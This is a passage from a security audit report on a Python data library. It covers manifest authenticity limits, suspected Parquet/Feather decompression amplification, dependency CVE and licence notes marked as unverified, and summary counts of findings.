### SEC-017: The manifest gives integrity, not authenticity
- **Status:** ACCEPTED_LIMITATION · **Severity:** P3
- **Location:** `publication.py:177-209`.
- **Detail:** anyone who can write the output directory can rewrite an artifact, its manifest and `CURRENT`, with consistent digests. "Verifiable manifest" (pyproject description) means "internally consistent" only.
- **Remediation:** document this; optionally support detached signatures (for example Sigstore or minisign) in a later release.
- **Acceptance criterion:** docs/privacy.md or SECURITY.md states that the manifest does not authenticate the producer.

### SEC-018: Parquet/Feather decompression and size amplification, and no field-length limit (not probed)
- **Status:** SUSPECTED · **Severity:** P2
- **Capability:** `.parquet`, `.feather`, `.arrow` ingestion.
- **Location:**
  - `ingestion/columnar.py:104, 116`: `pq.read_table` then `to_pandas` after only footer row and column checks.
  - `:140-146`: Feather `read_all()` happens before the row and cell checks.
- **Reasoning:** the row and column budgets are checked, but bytes are not. A 64 MiB file of dictionary- or RLE-encoded, zstd-compressed long strings can expand to many GB in Arrow and then again in pandas objects. Feather reads all data before any row or cell check. pyarrow is not installed in this venv, so this is unverified.
- **Remediation:** check the footer's `total_uncompressed_size` per row group (Parquet) against a budget before reading. Read Feather batch by batch with running row, cell and byte counts. Apply field length via `pyarrow.compute` before `to_pandas`.
- **Acceptance criterion:** a probe with a 1 MB Parquet file holding 1000 × 1M-char dictionary strings is refused before RSS exceeds 200 MB.

### Other observations (no separate finding)
- **Input symlinks are followed** (`p04 symlink_input_followed`). The caller chooses the path, so this is accepted.
- **CLI `transform --output/--lineage-out` overwrite** existing files and follow symlinks (`cli/main.py:819-822`), unlike the exclusive-create publication path. The caller chooses these paths. P3 hardening: refuse to overwrite without `--force`.
- **Benchmark records** CPU model, memory total, Python version and git SHA (`benchmark/harness.py:225-330`). This is host metadata in benchmark reports only, not in audit artifacts (C20).
- **xlsx without a `<dimension>` element** (valid per the spec, produced by some writers) is wrongly refused as empty (`p03 no_dim.xlsx → EmptyInputError`). This is functional, and it is fixed by the SEC-001 remediation.

---

## 3. Dependencies and licences (AUD-12)

**Tooling:** `pip-audit`, `safety`, `osv-scanner`, `trivy` and `grype` are **not installed**, and none was installed, per the instructions. The notes below are **UNVERIFIED**: they come from the reviewer's own knowledge (cut-off mid-2026) and were not checked against a vulnerability database. Run `pip-audit -r constraints/reference.txt` and `-r constraints/minimum.txt` in CI before release.

| Package | minimum.txt | reference.txt | Notes (UNVERIFIED) | Licence |
|---|---|---|---|---|
| numpy | 1.26.4 | 2.5.2 | No known advisory affecting the use here. `np.load` is not used (C1). | BSD-3-Clause |
| pandas | 2.1.4 | 3.0.5 | No known advisory for the paths used. `read_pickle` is not used. | BSD-3-Clause |
| scipy | 1.11.4 | 1.18.0 | Older CVE-2023-29824 was fixed well before 1.11. | BSD-3-Clause |
| scikit-learn | 1.6.1 | 1.9.0 | CVE-2024-5206 (TfidfVectorizer `stop_words_` retention) was fixed in 1.5.0, below the floor. | BSD-3-Clause |
| pyarrow (extra) | 14.0.1 | 25.0.1 | The floor correctly excludes CVE-2023-47248 (IPC/Parquet deserialization RCE, fixed in 14.0.1). Not installed here, so not exercised. | Apache-2.0 |
| openpyxl (extra) | 3.1.0 | 3.1.5 | Uses stdlib ElementTree (LXML=False, DEFUSEDXML=False observed). XML-bomb protection therefore relies on the **expat version of the Python build** (2.8.5 here). An old Python linked to expat < 2.4.1 would lose the protection that C5 shows. Consider declaring `defusedxml` in the `excel` extra (openpyxl picks it up automatically). | MIT |
| xlrd (extra) | 2.0.2 | 2.0.2 | 2.x reads BIFF `.xls` only. No known CVE. The project is in maintenance-only mode. | BSD-3-Clause |
| xlwt (dev) | 1.3.0 | 1.3.0 | Unmaintained; used only for test fixtures. | BSD-3-Clause |
| matplotlib (extra) | 3.9.0 | 3.11.2 | Pulls **Pillow**, which is **not pinned** in either constraints file. A resolver may pick any Pillow ≥ 8, and Pillow has had several image-parsing CVEs (for example CVE-2023-50447, CVE-2024-28219, fixed in 10.2/10.3). Observed here: pillow 13.0.0. Recommend pinning Pillow in both constraints files. | Matplotlib licence (PSF-style, BSD-compatible); Pillow: MIT-CMU |
| xgboost / lightgbm / catboost (extra) | 2.0.0 / 4.0.0 / 1.2 | 3.4.1 / 4.7.0 / 1.2.10 | Not installed here. The library does not load serialized models, so model-file deserialization advisories do not apply to current code paths. | Apache-2.0 / MIT / Apache-2.0 |
| pytest, build, twine, ruff, mypy | dev only | — | Not shipped at runtime. | MIT / MIT / Apache-2.0 / MIT / MIT |

**Licence compatibility:** every runtime and optional dependency listed is permissive (BSD, MIT, Apache-2.0, PSF-style). They are compatible with the project's Apache-2.0 licence. No copyleft runtime dependency was found.

**Supply chain:**
- Constraints pin versions but not **hashes** (`--require-hashes` is not used).
- `pyproject.toml` declares no upper bounds (deliberately).
- Transitive dependencies (Pillow, et_xmlfile, tzdata, python-dateutil, threadpoolctl, joblib via scikit-learn) are not pinned in the constraints files. joblib is present transitively but is not imported by the package (C1).
- Recommend a hash-pinned lock file for release builds and a scheduled `pip-audit` CI job.

---

## 4. Summary counts

- CONFIRMED P1: SEC-001, SEC-002.
- CONFIRMED P2: SEC-003, SEC-004, SEC-006, SEC-008, SEC-010.
- CONFIRMED P3: SEC-005 (the JSON/YAML/XML part; its Parquet/Feather part is unprobed and sits under SEC-018), SEC-007, SEC-009, SEC-011, SEC-012, SEC-013, SEC-014.

| Status | P0 | P1 | P2 | P3 | Total |
|---|---|---|---|---|---|
| CONFIRMED | 0 | 2 | 5 | 7 | 14 |
| SUSPECTED | 0 | 0 | 1 (SEC-018) | 0 | 1 |
| ACCEPTED_LIMITATION | 0 | 0 | 1 (SEC-015) | 2 (SEC-016, SEC-017) | 3 |

No unsafe deserialization, eval/exec, expression evaluation, SQL injection, XXE or YAML code-execution path was found. Those controls are VERIFIED (C1–C6). No P0 was found.
